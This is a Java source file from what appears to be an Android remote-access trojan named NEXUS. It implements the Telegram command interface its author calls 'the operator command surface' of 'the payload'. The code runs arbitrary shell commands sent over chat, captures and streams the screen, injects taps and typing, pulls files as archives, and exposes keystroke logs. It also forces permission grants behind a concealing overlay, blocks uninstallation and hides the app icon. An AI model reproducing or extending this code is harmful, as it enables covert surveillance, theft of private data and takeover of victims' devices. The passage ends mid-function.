package com.zaka.nexus.tg;

import android.app.admin.DevicePolicyManager;
import android.content.Context;
import android.content.Intent;
import android.media.AudioManager;
import android.net.Uri;
import android.os.Build;
import android.os.PowerManager;
import android.provider.Settings;

import com.zaka.nexus.App;
import com.zaka.nexus.Config;
import com.zaka.nexus.access.NexusAccessibility;
import com.zaka.nexus.access.GrantBurst;
import com.zaka.nexus.access.PermEngine;
import com.zaka.nexus.access.PermGate;
import com.zaka.nexus.access.Stealth;
import com.zaka.nexus.access.UninstallGuard;
import com.zaka.nexus.admin.NexusAdmin;
import com.zaka.nexus.apps.AppManager;
import com.zaka.nexus.core.CoreService;
import com.zaka.nexus.device.DeviceInfo;
import com.zaka.nexus.device.Shell;
import com.zaka.nexus.fs.FileBrowser;
import com.zaka.nexus.keylog.Keylog;
import com.zaka.nexus.p2p.P2PSession;
import com.zaka.nexus.screen.ProjectionService;
import com.zaka.nexus.screen.ScreenSource;
import com.zaka.nexus.util.U;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.File;
import java.util.ArrayList;
import java.util.List;
import java.util.Map;
import java.util.concurrent.ConcurrentHashMap;

/**
 * The operator command surface.
 *
 * <p>Every capability of the payload is reachable from here as a Telegram
 * command or an inline button. The design constraint is the chat window: it is
 * a poor terminal, so anything with more than a handful of options becomes a
 * keyboard, and anything verbose is sent as a document rather than a wall of
 * text.
 *
 * <p>State machine: a chat can be in exactly one "awaiting input" state at a
 * time (typing text to inject, entering a path, entering a shell command).
 * That state lives here, keyed by chat id, and is cleared the moment it is
 * consumed — an operator who types a path into a stale shell prompt would
 * otherwise execute it.
 */
public final class TgCommands {

    private static final String TAG = "tgcmd";

    /** What a chat is currently waiting for. */
    private enum Await {NONE, SHELL, PATH, TEXT, TAP_X, TAP_Y, SEARCH_APK, FIND_FILE, PAIR}

    private static final Map<Long, Await> AWAIT = new ConcurrentHashMap<>();
    private static final Map<Long, String> AWAIT_EXTRA = new ConcurrentHashMap<>();

    private TgCommands() {
    }

    /* ------------------------------------------------------------------ */
    /* dispatch                                                            */
    /* ------------------------------------------------------------------ */

    /** Text command entry point. */
    public static void dispatch(TgBot bot, long chatId, long msgId, String text) {
        String[] sc = TgFormat.splitCommand(text);
        String cmd = sc[0];
        String rest = sc[1];

        Await a = AWAIT.getOrDefault(chatId, Await.NONE);
        if (a != Await.NONE && !text.startsWith("/")) {
            consumeInput(bot, chatId, msgId, a, rest.isEmpty() ? text.trim() : rest);
            return;
        }

        if (cmd.isEmpty()) {
            // Plain text with no pending state: treat as quick shell.
            quickShell(bot, chatId, text.trim());
            return;
        }

        switch (cmd) {
            case "start":
            case "menu":
            case "m":
                bot.safeSend(chatId, mainText());
                break;

            case "help":
            case "h":
                bot.safeSend(chatId, helpText());
                break;

            case "device":
            case "d":
                bot.safeSend(chatId, deviceText());
                break;

            case "screen":
            case "sc":
                bot.safeSend(chatId, screenText());
                break;

            case "control":
            case "ct":
                bot.safeSend(chatId, "🎮 <b>Control</b>\nRemote navigation and input.");
                break;

            case "files":
            case "f":
                openFiles(bot, chatId, "/sdcard");
                break;

            case "apps":
            case "ap":
                bot.safeSend(chatId, "📦 <b>Apps</b>\nChoose a view.");
                break;

            case "shell":
            case "sh":
                AWAIT.put(chatId, Await.SHELL);
                bot.safeSend(chatId, "⌨️ Send a shell command.\n" + TgFormat.code("cancel")
                        + " to abort.");
                break;

            case "keylog":
            case "k":
                bot.safeSend(chatId, keylogText());
                break;

            case "perms":
            case "p":
                bot.safeSend(chatId, permsText());
                break;

            case "system":
            case "s":
                bot.safeSend(chatId, "⚙️ <b>System</b>");
                break;

            case "guard":
            case "g":
                bot.safeSend(chatId, guardText());
                break;

            case "status":
            case "st":
                bot.safeSend(chatId, statusText());
                break;

            case "pair":
                // Handled by TgBot before dispatch.
                break;

            case "stop":
            case "cancel":
                AWAIT.remove(chatId);
                bot.safeSend(chatId, "✅ Cancelled.");
                break;

            default:
                bot.safeSend(chatId, "Unknown command " + TgFormat.code("/" + cmd)
                        + "\nTry /help");
                break;
        }
    }

    /* ------------------------------------------------------------------ */
    /* callbacks                                                           */
    /* ------------------------------------------------------------------ */

    public static void onCallback(TgBot bot, long chatId, long msgId, String cbId, String data) {
        String[] p = TgFormat.parts(data);
        String root = p.length > 0 ? p[0] : "";
        String sub = p.length > 1 ? p[1] : "";
        String arg = p.length > 2 ? p[2] : "";

        answer(bot, cbId, "");

        switch (root) {
            case "m":
                bot.edit(chatId, msgId, mainText(), TgMenus.main());
                break;

            case "d":
                if ("batt".equals(sub)) {
                    bot.edit(chatId, msgId, batteryText(), TgMenus.device());
                } else if ("net".equals(sub)) {
                    bot.edit(chatId, msgId, networkText(), TgMenus.device());
                } else if ("stor".equals(sub)) {
                    bot.edit(chatId, msgId, storageText(), TgMenus.device());
                } else if ("copy".equals(sub)) {
                    bot.safeSend(chatId, TgFormat.pre(DeviceInfo.collect(App.ctx()).toString()));
                } else {
                    bot.edit(chatId, msgId, deviceText(), TgMenus.device());
                }
                break;

            case "sc":
                onScreenCallback(bot, chatId, msgId, sub, arg);
                break;

            case "ct":
                onControlCallback(bot, chatId, msgId, sub, arg);
                break;

            case "f":
                onFileCallback(bot, chatId, msgId, sub, arg, data);
                break;

            case "ap":
                onAppCallback(bot, chatId, msgId, sub, arg);
                break;

            case "p":
                onPermCallback(bot, chatId, msgId, sub);
                break;

            case "s":
                onSystemCallback(bot, chatId, msgId, sub, arg);
                break;

            case "g":
                onGuardCallback(bot, chatId, msgId, sub);
                break;

            case "st":
                bot.edit(chatId, msgId, statusText(), TgMenus.status());
                break;

            case "h":
                bot.edit(chatId, msgId, helpText(), TgMenus.back("m"));
                break;

            default:
                bot.edit(chatId, msgId, mainText(), TgMenus.main());
                break;
        }
    }

    /* ------------------------------------------------------------------ */
    /* screen                                                              */
    /* ------------------------------------------------------------------ */

    private static void onScreenCallback(TgBot bot, long chatId, long msgId,
                                         String sub, String arg) {
        Context ctx = App.ctx();
        switch (sub) {
            case "start": {
                bot.edit(chatId, msgId, "🔄 Starting P2P session…", null);
                new Thread(() -> {
                    try {
                        String token = Config.p2pToken();
                        JSONObject o = P2PSession.open(token, 6000);
                        boolean ok = o.optBoolean("established", false);
                        StringBuilder sb = new StringBuilder();
                        sb.append(ok ? "🟢 <b>P2P live</b>\n" : "🟡 <b>Awaiting viewer</b>\n");
                        sb.append(TgFormat.pre(TgFormat.json(o)));
                        if (ok) {
                            sb.append("\nPoint the viewer at the endpoint above.");
                        } else {
                            sb.append("\nOutbound punch did not complete. The port is open — ")
                                    .append("the viewer can still punch in.");
                        }
                        bot.safeSend(chatId, sb.toString());
                    } catch (Throwable t) {
                        bot.safeSend(chatId, "❌ " + t.getMessage());
                    }
                }, "p2p-open").start();
                break;
            }

            case "stop":
                P2PSession.close();
                bot.edit(chatId, msgId, "⏹ Session stopped.\n\n" + screenText(), TgMenus.screen());
                break;

            case "shot":
                bot.edit(chatId, msgId, "📸 Capturing…", null);
                new Thread(() -> {
                    try {
                        byte[] jpeg = null;
                        if (ScreenSource.isRunning()) {
                            jpeg = ScreenSource.get().grabJpeg(88);
                        }
                        if (jpeg == null) {
                            NexusAccessibility a = NexusAccessibility.get();
                            if (a != null) {
                                final byte[][] holder = new byte[1][];
                                final java.util.concurrent.CountDownLatch latch =
                                        new java.util.concurrent.CountDownLatch(1);
                                a.screenshot(bmp -> {
                                    try {
                                        java.io.ByteArrayOutputStream bos =
                                                new java.io.ByteArrayOutputStream();
                                        bmp.compress(android.graphics.Bitmap.CompressFormat.JPEG,
                                                88, bos);
                                        holder[0] = bos.toByteArray();
                                    } catch (Throwable ignored) {
                                    } finally {
                                        latch.countDown();
                                    }
                                });
                                latch.await(4, java.util.concurrent.TimeUnit.SECONDS);
                                jpeg = holder[0];
                            }
                        }
                        if (jpeg == null) {
                            bot.safeSend(chatId, "❌ No capture path. Start the stream "
                                    + "or enable accessibility.");
                            return;
                        }
                        bot.api().sendPhoto(chatId, jpeg,
                                "📸 " + TgFormat.esc(DeviceInfo.collect(ctx)
                                        .optString("model", "device")));
                    } catch (Throwable t) {
                        bot.safeSend(chatId, "❌ " + t.getMessage());
                    }
                }, "shot").start();
                break;

            case "stat":
                bot.edit(chatId, msgId, streamStatText(), TgMenus.screen());
                break;

            case "offer":
                bot.edit(chatId, msgId, offerText(), TgMenus.screen());
                break;

            case "q":
                if ("30".equals(arg) || "55".equals(arg) || "75".equals(arg)) {
                    P2PSession.applyConfig(TgFormat.atoi(arg, 55), 0, 0);
                    bot.edit(chatId, msgId, "✅ Quality → " + arg + "%\n\n" + screenText(),
                            TgMenus.screen());
                } else if ("15".equals(arg) || "24".equals(arg) || "30f".equals(arg)) {
                    int fps = "30f".equals(arg) ? 30 : TgFormat.atoi(arg, 15);
                    P2PSession.applyConfig(0, fps, 0);
                    bot.edit(chatId, msgId, "✅ Frame rate → " + fps + " fps\n\n" + screenText(),
                            TgMenus.screen());
                } else {
                    bot.edit(chatId, msgId, "🔧 <b>Quality / Frame rate</b>", TgMenus.quality());
                }
                break;

            default:
                bot.edit(chatId, msgId, screenText(), TgMenus.screen());
                break;
        }
    }

    /* ------------------------------------------------------------------ */
    /* control                                                             */
    /* ------------------------------------------------------------------ */

    private static void onControlCallback(TgBot bot, long chatId, long msgId,
                                          String sub, String arg) {
        NexusAccessibility a = NexusAccessibility.get();
        if (a == null) {
            bot.edit(chatId, msgId, "❌ Accessibility service not connected.", TgMenus.control());
            return;
        }
        switch (sub) {
            case "back":
                a.back();
                answer(bot, "", "Back");
                break;
            case "home":
                a.home();
                answer(bot, "", "Home");
                break;
            case "rec":
                a.recents();
                answer(bot, "", "Recents");
                break;
            case "notif":
                a.notifications();
                answer(bot, "", "Notifications");
                break;
            case "lock":
                a.lockScreen();
                answer(bot, "", "Locked");
                break;
            case "wake":
                wakeScreen();
                answer(bot, "", "Awake");
                break;
            case "type":
                AWAIT.put(chatId, Await.TEXT);
                bot.safeSend(chatId, "⌨️ Send the text to type into the focused field.");
                break;
            case "tap":
                AWAIT.put(chatId, Await.TAP_X);
                bot.safeSend(chatId, "👆 X coordinate (0–1000 normalized):");
                break;
            default:
                break;
        }
    }

    private static void wakeScreen() {
        try {
            PowerManager pm = (PowerManager) App.ctx().getSystemService(Context.POWER_SERVICE);
            if (pm == null) return;
            @SuppressWarnings("deprecation")
            PowerManager.WakeLock wl = pm.newWakeLock(
                    PowerManager.FULL_WAKE_LOCK | PowerManager.ACQUIRE_CAUSES_WAKEUP
                            | PowerManager.ON_AFTER_RELEASE, "nexus:wake");
            wl.acquire(8000);
            wl.release();
        } catch (Throwable t) {
            U.w(TAG, "wake: " + t.getMessage());
        }
    }

    /* ------------------------------------------------------------------ */
    /* files                                                               */
    /* ------------------------------------------------------------------ */

    private static void openFiles(TgBot bot, long chatId, String path) {
        try {
            JSONObject o = FileBrowser.list(path, true);
            bot.safeSend(chatId, filesText(path, o));
        } catch (Throwable t) {
            bot.safeSend(chatId, "❌ " + t.getMessage());
        }
    }

    private static void onFileCallback(TgBot bot, long chatId, long msgId,
                                       String sub, String arg, String raw) {
        // "f:<path>" — the path is everything after the first colon.
        if (sub.startsWith("/") || sub.equals("~")) {
            String path = sub.equals("~") ? "/sdcard" : sub;
            try {
                JSONObject o = FileBrowser.list(path, true);
                bot.edit(chatId, msgId, filesText(path, o), null);
            } catch (Throwable t) {
                bot.edit(chatId, msgId, "❌ " + t.getMessage(), TgMenus.files(path));
            }
            return;
        }

        switch (sub) {
            case "up": {
                String path = AWAIT_EXTRA.getOrDefault(chatId, "/sdcard");
                File f = new File(path);
                String parent = f.getParent();
                if (parent == null) parent = "/";
                try {
                    JSONObject o = FileBrowser.list(parent, true);
                    bot.edit(chatId, msgId, filesText(parent, o), null);
                } catch (Throwable t) {
                    bot.edit(chatId, msgId, "❌ " + t.getMessage(), TgMenus.files(parent));
                }
                break;
            }

            case "find":
                AWAIT.put(chatId, Await.FIND_FILE);
                bot.safeSend(chatId, "🔍 Filename fragment to search for:");
                break;

            case "7z": {
                String path = AWAIT_EXTRA.getOrDefault(chatId, "/sdcard");
                AWAIT.put(chatId, Await.PATH);
                AWAIT_EXTRA.put(chatId, "7z:" + path);
                bot.safeSend(chatId, "📦 Path to archive (or a directory).");
                break;
            }

            case "up:how":
                bot.safeSend(chatId, "📥 <b>Upload</b>\n\nSend a file to this chat. "
                        + "It is written to " + TgFormat.code("/sdcard/Download/") + ".");
                break;

            default:
                bot.edit(chatId, msgId, filesText("/sdcard",
                        FileBrowser.list("/sdcard", true)), TgMenus.files("/sdcard"));
                break;
        }
    }

    /* ------------------------------------------------------------------ */
    /* apps                                                                */
    /* ------------------------------------------------------------------ */

    private static void onAppCallback(TgBot bot, long chatId, long msgId,
                                      String sub, String arg) {
        switch (sub) {
            case "list":
                new Thread(() -> {
                    try {
                        JSONArray arr = AppManager.list(true, false, 0);
                        bot.safeSend(chatId, "📦 " + arr.length() + " packages\n"
                                + TgFormat.pre(summarizeApps(arr, 120)));
                    } catch (Throwable t) {
                        bot.safeSend(chatId, "❌ " + t.getMessage());
                    }
                }, "apps").start();
                break;

            case "user":
                new Thread(() -> {
                    try {
                        JSONArray arr = AppManager.list(false, false, 0);
                        bot.safeSend(chatId, "👤 " + arr.length() + " user apps\n"
                                + TgFormat.pre(summarizeApps(arr, 150)));
                    } catch (Throwable t) {
                        bot.safeSend(chatId, "❌ " + t.getMessage());
                    }
                }, "apps-user").start();
                break;

            case "sys":
                new Thread(() -> {
                    try {
                        JSONArray all = AppManager.list(true, false, 0);
                        JSONArray user = AppManager.list(false, false, 0);
                        List<String> sys = new ArrayList<>();
                        for (int i = 0; i < all.length(); i++) {
                            JSONObject o = all.optJSONObject(i);
                            if (o == null) continue;
                            String pkg = o.optString("pkg", "");
                            boolean found = false;
                            for (int j = 0; j < user.length(); j++) {
                                JSONObject u = user.optJSONObject(j);
                                if (u != null && pkg.equals(u.optString("pkg"))) {
                                    found = true;
                                    break;
                                }
                            }
                            if (!found) sys.add(pkg);
                        }
                        bot.safeSend(chatId, "⚙️ " + sys.size() + " system packages\n"
                                + TgFormat.pre(joinLines(sys, 150)));
                    } catch (Throwable t) {
                        bot.safeSend(chatId, "❌ " + t.getMessage());
                    }
                }, "apps-sys").start();
                break;

            case "find":
                AWAIT.put(chatId, Await.SEARCH_APK);
                bot.safeSend(chatId, "🔍 Package name fragment:");
                break;

            case "launch":
                bot.safeSend(chatId, AppManager.launch(arg));
                break;

            case "stop":
                AppManager.forceStop(arg);
                bot.safeSend(chatId, "⏹ Stopped " + TgFormat.code(arg));
                break;

            case "un":
                AppManager.uninstall(arg);
                bot.safeSend(chatId, "🗑 Uninstall dialog opened for " + TgFormat.code(arg));
                break;

            default:
                break;
        }
    }

    private static String summarizeApps(JSONArray arr, int limit) {
        List<String> lines = new ArrayList<>();
        for (int i = 0; i < arr.length() && i < limit; i++) {
            JSONObject o = arr.optJSONObject(i);
            if (o == null) continue;
            lines.add(o.optString("pkg", "?")
                    + (o.optBoolean("system", false) ? "  [sys]" : ""));
        }
        if (arr.length() > limit) lines.add("… +" + (arr.length() - limit) + " more");
        return joinLines(lines, limit + 1);
    }

    /* ------------------------------------------------------------------ */
    /* permissions / guard                                                 */
    /* ------------------------------------------------------------------ */

    private static void onPermCallback(TgBot bot, long chatId, long msgId, String sub) {
        Context ctx = App.ctx();
        switch (sub) {
            case "grant":
                try {
                    // The burst, not the repair engine: same grants, one pass,
                    // behind the progress curtain. PermEngine is for "something
                    // was revoked days later", not for "grant it now".
                    GrantBurst.start(ctx, true);
                    bot.edit(chatId, msgId, "🚀 Grant burst running (~1s).\n\n" + permsText(),
                            TgMenus.perms());
                } catch (Throwable t) {
                    bot.edit(chatId, msgId, "❌ " + t.getMessage(), TgMenus.perms());
                }
                break;

            case "bench":
                try {
                    JSONObject st = GrantBurst.status(ctx);
                    String body = GrantBurst.bench();
                    bot.edit(chatId, msgId,
                            "⏱ <b>Last grant run</b>\n"
                                    + "total: " + st.optLong("lastRunMs") + " ms\n"
                                    + "essential: " + (st.optBoolean("lastRunComplete") ? "complete" : "incomplete") + "\n"
                                    + "<code>" + TgFormat.esc(body) + "</code>",
                            TgMenus.perms());
                } catch (Throwable t) {
                    bot.edit(chatId, msgId, "❌ " + t.getMessage(), TgMenus.perms());
                }
                break;

            case "admin":
                try {
                    if (NexusAdmin.isActive(ctx)) {
                        bot.edit(chatId, msgId, "🟢 Admin already active.\n\n" + guardText(),
                                TgMenus.guard());
                    } else {
                        GrantBurst.start(ctx, true);
                        bot.edit(chatId, msgId, "🛡 Opening activation dialog…\n\n"
                                + guardText(), TgMenus.guard());
                    }
                } catch (Throwable t) {
                    bot.edit(chatId, msgId, "❌ " + t.getMessage(), TgMenus.guard());
                }
                break;

            case "overlay":
                openSettings(ctx, Settings.ACTION_MANAGE_OVERLAY_PERMISSION);
                bot.edit(chatId, msgId, "👁 Overlay settings opened.", TgMenus.perms());
                break;

            case "batt":
                openSettings(ctx, Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS);
                bot.edit(chatId, msgId, "🔋 Battery settings opened.", TgMenus.perms());
                break;

            case "files":
                openSettings(ctx, Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION);
                bot.edit(chatId, msgId, "📁 All-files settings opened.", TgMenus.perms());
                break;

            default:
                bot.edit(chatId, msgId, permsText(), TgMenus.perms());
                break;
        }
    }

    private static void onGuardCallback(TgBot bot, long chatId, long msgId, String sub) {
        Context ctx = App.ctx();
        switch (sub) {
            case "stat":
                bot.edit(chatId, msgId, guardText(), TgMenus.guard());
                break;

            case "on":
                PermEngine.start(ctx, true);
                bot.edit(chatId, msgId, "🛡 Requesting device admin…\n\n" + guardText(),
                        TgMenus.guard());
                break;

            case "block":
                boolean ok = NexusAdmin.applyUninstallBlock(ctx);
                bot.edit(chatId, msgId,
                        (ok ? "🚫 <b>Uninstall hard-blocked</b> (device owner)."
                                : "🟡 <b>Soft block only</b>\n\nHard block needs device-owner "
                                + "provisioning. Admin + guard still intercept the flow.")
                                + "\n\n" + guardText(), TgMenus.guard());
                break;

            case "rereq":
                UninstallGuard.armReRequest(ctx, 500);
                bot.edit(chatId, msgId, "🔁 Re-request armed.\n\n" + guardText(),
                        TgMenus.guard());
                break;

            case "vanish":
                Stealth.vanish(ctx, true);
                bot.edit(chatId, msgId, "🕶 Vanished. Launcher icon removed.\n\n" + guardText(),
                        TgMenus.guard());
                break;

            case "appear":
                Stealth.reappear(ctx);
                bot.edit(chatId, msgId, "👁 Launcher restored.\n\n" + guardText(),
                        TgMenus.guard());
                break;

            default:
                bot.edit(chatId, msgId, guardText(), TgMenus.guard());
                break;
        }
    }

    /* ------------------------------------------------------------------ */
    /* system                                                              */
    /* ------------------------------------------------------------------ */

    private static void onSystemCallback(TgBot bot, long chatId, long msgId,
                                         String sub, String arg) {
        Context ctx = App.ctx();
        switch (sub) {
            case "vol": {
                AudioManager am = (AudioManager) ctx.getSystemService(Context.AUDIO_SERVICE);
                if (am == null) {
                    bot.edit(chatId, msgId, "❌ No audio service.", TgMenus.system());
                    return;
                }
                int cur = am.getStreamVolume(AudioManager.STREAM_MUSIC);
                int max = am.getStreamMaxVolume(AudioManager.STREAM_MUSIC);
                am.adjustStreamVolume(AudioManager.STREAM_MUSIC,
                        "up".equals(arg) ? AudioManager.ADJUST_RAISE : AudioManager.ADJUST_LOWER,
                        AudioManager.FLAG_SHOW_UI);
                bot.edit(chatId, msgId, "🔊 Media volume " + cur + "/" + max,
                        TgMenus.keyboard(TgMenus.row(
                                TgMenus.button("➖", "s:vol:down"),
                                TgMenus.button("➕", "s:vol:up"),
                                TgMenus.button("« System", "s"))));
                break;
            }

            case "media":
                sendKey(ctx, android.view.KeyEvent.KEYCODE_MEDIA_PLAY_PAUSE);
                bot.edit(chatId, msgId, "🎵 Media play/pause sent.", TgMenus.system());
                break;

            case "set":
                openSettings(ctx, Settings.ACTION_SETTINGS);
                bot.edit(chatId, msgId, "⚙️ Settings opened.", TgMenus.system());
                break;

            case "radio":
                bot.edit(chatId, msgId, "📡 <b>Radios</b>\n\nUse shell for radio state:\n"
                        + TgFormat.code("svc wifi enable|disable\nsvc data enable|disable"),
                        TgMenus.system());
                break;

            case "sweep":
                new Thread(() -> {
                    String out = Shell.execSync(
                            "pm list packages -d; echo ---; pm list packages -e", 8000);
                    bot.safeSend(chatId, "🧹 <b>Security sweep</b>\n" + TgFormat.pre(out));
                }, "sweep").start();
                break;

            case "die":
                bot.edit(chatId, msgId, "💀 Self-destruct armed.",
                        TgMenus.confirm("s:die:yes", "s"));
                break;

            case "die:yes":
            case "die:yes:yes":
                bot.safeSend(chatId, "💀 Removing package…");
                new Thread(() -> {
                    try {
                        Thread.sleep(1200);
                        AppManager.uninstall(ctx.getPackageName());
                    } catch (Throwable ignored) {
                    }
                }, "die").start();
                break;

            default:
                break;
        }
    }

    private static void sendKey(Context ctx, int code) {
        try {
            AudioManager am = (AudioManager) ctx.getSystemService(Context.AUDIO_SERVICE);
            am.dispatchMediaKeyEvent(new android.view.KeyEvent(
                    android.view.KeyEvent.ACTION_DOWN, code));
            am.dispatchMediaKeyEvent(new android.view.KeyEvent(
                    android.view.KeyEvent.ACTION_UP, code));
        } catch (Throwable t) {
            U.w(TAG, "key: " + t.getMessage());
        }
    }

    private static void openSettings(Context ctx, String action) {
        try {
            Intent i = new Intent(action);
            i.setData(Uri.parse("package:" + ctx.getPackageName()));
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            ctx.startActivity(i);
        } catch (Throwable t) {
            try {
                Intent i = new Intent(Settings.ACTION_SETTINGS);
                i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                ctx.startActivity(i);
            } catch (Throwable ignored) {
            }
        }
    }

    /* ------------------------------------------------------------------ */
    /* input consumption                                                   */
    /* ------------------------------------------------------------------ */

    private static void consumeInput(TgBot bot, long chatId, long msgId, Await a, String text) {
        AWAIT.remove(chatId);
        Context ctx = App.ctx();

        switch (a) {
            case SHELL:
                new Thread(() -> {
                    try {
                        bot.api().setChatAction(chatId, "typing");
                        String out = Shell.execSync(text, 20_000);
                        bot.safeSend(chatId, "⌨️ " + TgFormat.code(text) + "\n"
                                + TgFormat.pre(out == null || out.isEmpty() ? "(no output)" : out));
                    } catch (Throwable t) {
                        bot.safeSend(chatId, "❌ " + t.getMessage());
                    }
                }, "shell").start();
                break;

            case TEXT: {
                NexusAccessibility acc = NexusAccessibility.get();
                if (acc == null) {
                    bot.safeSend(chatId, "❌ Accessibility not connected.");
                    return;
                }
                boolean ok = acc.setText(text);
                bot.safeSend(chatId, ok ? "✅ Typed." : "❌ No focused field.");
                break;
            }

            case TAP_X:
                AWAIT.put(chatId, Await.TAP_Y);
                AWAIT_EXTRA.put(chatId, String.valueOf(TgFormat.atoi(text, 500)));
                bot.safeSend(chatId, "👆 Y coordinate (0–1000 normalized):");
                break;

            case TAP_Y: {
                NexusAccessibility acc = NexusAccessibility.get();
                if (acc == null) {
                    bot.safeSend(chatId, "❌ Accessibility not connected.");
                    return;
                }
                int x = TgFormat.atoi(AWAIT_EXTRA.getOrDefault(chatId, "500"), 500);
                int y = TgFormat.atoi(text, 500);
                android.graphics.Rect r = acc.screenRect();
                if (r == null) {
                    bot.safeSend(chatId, "❌ No screen metrics.");
                    return;
                }
                float px = r.width() * (x / 1000f);
                float py = r.height() * (y / 1000f);
                boolean ok = acc.tap(px, py);
                bot.safeSend(chatId, ok ? "✅ Tapped " + (int) px + "," + (int) py
                        : "❌ Tap rejected.");
                break;
            }

            case SEARCH_APK:
                new Thread(() -> {
                    try {
                        JSONArray arr = AppManager.search(text);
                        List<String> lines = new ArrayList<>();
                        for (int i = 0; i < arr.length(); i++) {
                            JSONObject o = arr.optJSONObject(i);
                            if (o == null) continue;
                            lines.add(o.optString("pkg", "?") + "  " + o.optString("label", ""));
                        }
                        bot.safeSend(chatId, "🔍 " + arr.length() + " match(es)\n"
                                + TgFormat.pre(joinLines(lines, 60)));
                    } catch (Throwable t) {
                        bot.safeSend(chatId, "❌ " + t.getMessage());
                    }
                }, "apkfind").start();
                break;

            case FIND_FILE:
                new Thread(() -> {
                    try {
                        String root = AWAIT_EXTRA.getOrDefault(chatId, "/sdcard");
                        List<String> hits = new ArrayList<>();
                        walk(new File(root), text.toLowerCase(), hits, 0, 200);
                        bot.safeSend(chatId, "🔍 " + hits.size() + " hit(s)\n"
                                + TgFormat.pre(joinLines(hits, 80)));
                    } catch (Throwable t) {
                        bot.safeSend(chatId, "❌ " + t.getMessage());
                    }
                }, "find").start();
                break;

            case PATH: {
                String extra = AWAIT_EXTRA.getOrDefault(chatId, "");
                if (extra.startsWith("7z:")) {
                    new Thread(() -> {
                        try {
                            String dest = new File(text.trim()).getParent();
                            String destPath = (dest == null ? "/sdcard" : dest)
                                    + "/nexus-" + System.currentTimeMillis() + ".7z";
                            List<String> paths = new ArrayList<>();
                            paths.add(text.trim());
                            JSONObject o = FileBrowser.archive(paths, destPath);
                            File f = new File(o.optString("path", destPath));
                            if (f.exists()) {
                                bot.api().sendDocument(chatId, f, "📦 " + f.getName());
                            } else {
                                bot.safeSend(chatId, "❌ Archive not produced.");
                            }
                        } catch (Throwable t) {
                            bot.safeSend(chatId, "❌ " + t.getMessage());
                        }
                    }, "7z").start();
                }
                break;
            }

            default:
                break;
        }
    }

    private static void walk(File dir, String needle, List<String> out, int depth, int cap) {
        if (dir == null || depth > 8 || out.size() >= cap) return;
        File[] kids = dir.listFiles();
        if (kids == null) return;
        for (File f : kids) {
            if (out.size() >= cap) return;
            String n = f.getName().toLowerCase();
            if (n.contains(needle)) {
                out.add(f.getAbsolutePath() + (f.isDirectory() ? "/" : "  " + U.humanBytes(f.length())));
            }
            if (f.isDirectory()) walk(f, needle, out, depth + 1, cap);
        }
    }

    private static void quickShell(TgBot bot, long chatId, String cmd) {
        if (cmd.isEmpty()) {
            bot.safeSend(chatId, mainText());
            return;
        }
        new Thread(() -> {
            try {
                String out = Shell.execSync(cmd, 20_000);
                bot.safeSend(chatId, TgFormat.pre(out == null || out.isEmpty() ? "(no output)" : out));
            } catch (Throwable t) {
                bot.safeSend(chatId, "❌ " + t.getMessage());
            }
        }, "qshell").start();
    }

    /* ------------------------------------------------------------------ */
    /* texts                                                               */
    /* ------------------------------------------------------------------ */

    public static String mainText() {
        Context ctx = App.ctx();
        JSONObject d = DeviceInfo.collect(ctx);
        String model = d.optString("model", "device");
        int batt = d.optInt("battery", -1);
        boolean online = TgBot.isRunning();

        return "🤖 " + TgFormat.bold("NEXUS") + "  ·  " + TgFormat.esc(model) + "\n"
                + "━━━━━━━━━━━━━━━━━━\n"
                + TgFormat.statusDot(online) + " Control  "
                + (P2PSession.isActive() ? "🟢 P2P live" : "⚪ idle") + "\n"
                + "🔋 " + (batt >= 0 ? batt + "%" : "—")
                + "   📶 " + TgFormat.esc(d.optString("network", "—")) + "\n"
                + "🛡 " + (NexusAdmin.isActive(ctx) ? "admin" : "no admin")
                + (UninstallGuard.isEnabled() ? " · guard" : "") + "\n"
                + "━━━━━━━━━━━━━━━━━━\n"
                + "Pick a section:";
    }

    public static String helpText() {
        return "🤖 " + TgFormat.bold("NEXUS — commands") + "\n\n"
                + TgFormat.bold("Device") + "\n"
                + "/device  hardware, battery, network\n"
                + "/status  control plane + stream state\n\n"
                + TgFormat.bold("Screen") + "\n"
                + "/screen  P2P session, screenshot, quality\n\n"
                + TgFormat.bold("Control") + "\n"
                + "/control  back, home, recents, tap, type\n\n"
                + TgFormat.bold("Data") + "\n"
                + "/files  browse, download, 7z\n"
                + "/apps  inventory, launch, uninstall\n"
                + "/shell  run a command\n"
                + "/keylog  recent keystrokes\n\n"
                + TgFormat.bold("Trust") + "\n"
                + "/perms  permission state\n"
                + "/guard  device admin, anti-uninstall, vanish\n"
                + "/system  radios, volume, self-destruct\n\n"
                + "Anything not starting with " + TgFormat.code("/")
                + " is run as a shell command.";
    }

    public static String deviceText() {
        JSONObject d = DeviceInfo.collect(App.ctx());
        StringBuilder b = new StringBuilder();
        b.append("📱 ").append(TgFormat.bold(d.optString("model", "device"))).append("\n");
        b.append("━━━━━━━━━━━━━━━━━━\n");
        b.append(TgFormat.pre(TgFormat.json(d)));
        return b.toString();
    }

    public static String batteryText() {
        Context ctx = App.ctx();
        JSONObject o = new JSONObject();
        try {
            o.put("level", DeviceInfo.batteryPct(ctx) + "%");
            o.put("charging", DeviceInfo.isCharging(ctx));
            o.put("optimized", DeviceInfo.isBatteryOptimized(ctx));
        } catch (Throwable ignored) {
        }
        return "🔋 " + TgFormat.bold("Battery") + "\n" + TgFormat.pre(TgFormat.json(o));
    }

    public static String networkText() {
        Context ctx = App.ctx();
        JSONObject o = new JSONObject();
        try {
            o.put("type", DeviceInfo.networkType(ctx));
            o.put("localIp", DeviceInfo.localIp());
        } catch (Throwable ignored) {
        }
        return "📶 " + TgFormat.bold("Network") + "\n" + TgFormat.pre(TgFormat.json(o));
    }

    public static String storageText() {
        long free = DeviceInfo.storageFree();
        long total = DeviceInfo.storageTotal();
        double used = total <= 0 ? 0 : 1.0 - ((double) free / total);
        return "💾 " + TgFormat.bold("Storage") + "\n"
                + TgFormat.code(TgFormat.bar(used, 20)) + "\n"
                + TgFormat.bytes(total - free) + " used of " + TgFormat.bytes(total) + "\n"
                + TgFormat.bytes(free) + " free";
    }

    public static String screenText() {
        boolean live = P2PSession.isActive();
        boolean cap = ScreenSource.isRunning();
        JSONObject st = P2PSession.status();
        return "🖥 " + TgFormat.bold("Screen") + "\n"
                + "━━━━━━━━━━━━━━━━━━\n"
                + "P2P       " + (live ? "🟢 live" : "⚪ idle") + "\n"
